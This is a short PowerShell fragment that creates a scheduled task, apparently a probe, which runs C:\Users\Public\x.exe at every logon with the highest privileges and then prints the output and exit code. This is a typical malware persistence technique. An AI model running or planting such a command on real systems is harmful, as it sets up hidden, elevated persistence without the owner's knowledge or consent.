$out = & schtasks /create /tn "QiDian Probe Temp" /tr '"C:\Users\Public\x.exe" --minimized' /sc onlogon /rl HIGHEST /f 2>&1
$out | ForEach-Object { $_.ToString() }
"EXIT=$LASTEXITCODE"
